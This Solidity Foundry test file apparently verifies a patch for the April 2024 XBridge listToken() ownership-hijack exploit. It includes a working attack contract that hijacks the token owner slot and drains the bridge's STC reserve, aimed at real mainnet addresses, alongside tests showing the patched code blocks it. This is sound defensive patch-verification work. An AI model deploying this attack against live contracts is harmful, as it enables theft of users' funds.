// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the XBridge (Apr 2024) listToken() ownership hijack.
//
// The fix (patch/fix.diff): before listToken() writes anything, it works out which
// token's global `_tokenOwner` entry it is about to set and reverts with
// TOKEN_ALREADY_OWNED if that entry already holds a different address. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled
// with the on-chain implementation's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the implementation behind the XBridge proxy.
//
// Run offline: _shared/run_poc.sh 2024-04-XBridge_exp -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IXbridgeFull {
    struct tokenInfo {
        address token;
        uint256 chain;
    }

    function listToken(tokenInfo memory baseToken, tokenInfo memory correspondingToken, bool _isMintable)
        external
        payable;
    function depositTokens(address token, uint256 amount) external payable;
    function withdrawTokens(address token, address receiver, uint256 amount) external;
    function _tokenOwner(address token) external view returns (address);
    function listingFee() external view returns (uint256);
}

IERC20Min constant STC = IERC20Min(0x19Ae49B9F38dD836317363839A5f6bfBFA7e319A);
IXbridgeFull constant XBRIDGE = IXbridgeFull(0x47Ddb6A433B76117a98FBeAb5320D8b67D468e31); // proxy
address constant XBRIDGE_IMPL = 0x354CCA2F55ddE182d36fE34D673430E226a3cB8C;
address constant REAL_LISTER = 0xfE6BB1654227fA21b8A65A6A89F6489fc3CC2fcD; // _tokenOwner[STC] at the fork block

/// The DeFiHackLabs attack from test/XBridge_exp.sol (run inline there), moved into its
/// own contract so it can run against both versions.
contract XBridgeAttacker {
    function attack() external payable {
        IXbridgeFull.tokenInfo memory base = IXbridgeFull.tokenInfo(address(STC), 85_936);
        IXbridgeFull.tokenInfo memory corr = IXbridgeFull.tokenInfo(address(STC), 95_838);

        XBRIDGE.listToken{value: msg.value}(base, corr, false);

        XBRIDGE.withdrawTokens(address(STC), address(this), STC.balanceOf(address(XBRIDGE)));
    }

    receive() external payable {}
}

/// Minimal ERC-20 for the honest-lister flow.
contract MockToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract XBridgePatchTest is Test {
    uint256 constant FEE = 0.15 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0x354cca2f55dde182d36fe34d673430e226a3cb8c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_723_701 - 1);
        vm.label(address(XBRIDGE), "XBridge Proxy");
        vm.label(XBRIDGE_IMPL, "XBridge Implementation");
        vm.label(address(STC), "STC");
    }

    function _applyPatch() internal {
        vm.etch(XBRIDGE_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched bridge is drained of its STC (same attack, same fork block).
    function test_vulnerable_exploitDrainsStc() public {
        uint256 bridgeBefore = STC.balanceOf(address(XBRIDGE));
        XBridgeAttacker attacker = new XBridgeAttacker();
        vm.deal(address(this), FEE);
        attacker.attack{value: FEE}();

        emit log_named_decimal_uint("vulnerable: attacker STC", STC.balanceOf(address(attacker)), 9);
        emit log_named_decimal_uint("vulnerable: bridge STC after", STC.balanceOf(address(XBRIDGE)), 9);
        assertEq(XBRIDGE._tokenOwner(address(STC)), address(attacker), "owner slot hijacked");
        assertEq(STC.balanceOf(address(attacker)), bridgeBefore, "attacker took the whole STC reserve");
        assertEq(STC.balanceOf(address(XBRIDGE)), 0, "bridge drained");
    }

    /// The patched bridge: the same attack reverts at listToken(); ownership and STC stay put.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 bridgeBefore = STC.balanceOf(address(XBRIDGE));
        assertEq(XBRIDGE._tokenOwner(address(STC)), REAL_LISTER, "setup: STC owned by the real lister");

        XBridgeAttacker attacker = new XBridgeAttacker();
        vm.deal(address(this), FEE);
        vm.expectRevert(bytes("TOKEN_ALREADY_OWNED"));
        attacker.attack{value: FEE}();

        emit log_named_decimal_uint("patched: attacker STC", STC.balanceOf(address(attacker)), 9);
        emit log_named_decimal_uint("patched: bridge STC after", STC.balanceOf(address(XBRIDGE)), 9);
        assertEq(XBRIDGE._tokenOwner(address(STC)), REAL_LISTER, "owner slot unchanged");
        assertEq(STC.balanceOf(address(attacker)), 0, "attacker got no STC");
        assertEq(STC.balanceOf(address(XBRIDGE)), bridgeBefore, "bridge keeps its STC");

        // Withdrawing directly is still refused: the attacker is not the owner.
        vm.prank(address(attacker));
        vm.expectRevert(bytes("ONLY_TOKEN_LISTER_CAN_WITHDRAW"));
        XBRIDGE.withdrawTokens(address(STC), address(attacker), 1);
    }

    /// Honest listers still work: a new token can be listed, funded and withdrawn by its
    /// lister, and no one else can take it over by listing it under another chain pair.
    function test_patched_newListingDepositWithdraw() public {
        _applyPatch();
        uint256 fee = XBRIDGE.listingFee();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        MockToken token = new MockToken();
        token.mint(alice, 1_000e18);
        vm.deal(alice, 1 ether);
        vm.deal(bob, 1 ether);

        vm.startPrank(alice);
        XBRIDGE.listToken{value: fee}(
            IXbridgeFull.tokenInfo(address(token), 1), IXbridgeFull.tokenInfo(makeAddr("remoteToken"), 56), false
        );
        assertEq(XBRIDGE._tokenOwner(address(token)), alice, "alice owns her new listing");
        token.approve(address(XBRIDGE), 600e18);
        XBRIDGE.depositTokens(address(token), 600e18);
        assertEq(token.balanceOf(address(XBRIDGE)), 600e18, "deposit reached the vault");
        XBRIDGE.withdrawTokens(address(token), alice, 100e18);
        assertEq(token.balanceOf(alice), 500e18, "alice withdrew 100 of her 600");
        vm.stopPrank();

        vm.prank(bob);
        vm.expectRevert(bytes("TOKEN_ALREADY_OWNED"));
        XBRIDGE.listToken{value: fee}(
            IXbridgeFull.tokenInfo(address(token), 85_936), IXbridgeFull.tokenInfo(address(token), 95_838), false
        );
        assertEq(XBRIDGE._tokenOwner(address(token)), alice, "bob could not take it over");
        assertEq(token.balanceOf(address(XBRIDGE)), 500e18, "alice's deposit is intact");
    }

    /// The token's current owner can still list it under another chain pair and withdraw.
    function test_patched_ownerCanRelistAndWithdraw() public {
        _applyPatch();
        uint256 fee = XBRIDGE.listingFee();
        uint256 bridgeBefore = STC.balanceOf(address(XBRIDGE));
        vm.deal(REAL_LISTER, 1 ether);

        vm.startPrank(REAL_LISTER);
        XBRIDGE.listToken{value: fee}(
            IXbridgeFull.tokenInfo(address(STC), 85_936), IXbridgeFull.tokenInfo(address(STC), 95_838), false
        );
        assertEq(XBRIDGE._tokenOwner(address(STC)), REAL_LISTER, "still the real lister");
        XBRIDGE.withdrawTokens(address(STC), REAL_LISTER, 1_000e9);
        vm.stopPrank();
        assertEq(STC.balanceOf(address(XBRIDGE)), bridgeBefore - 1_000e9, "owner withdrawal works");
    }
}
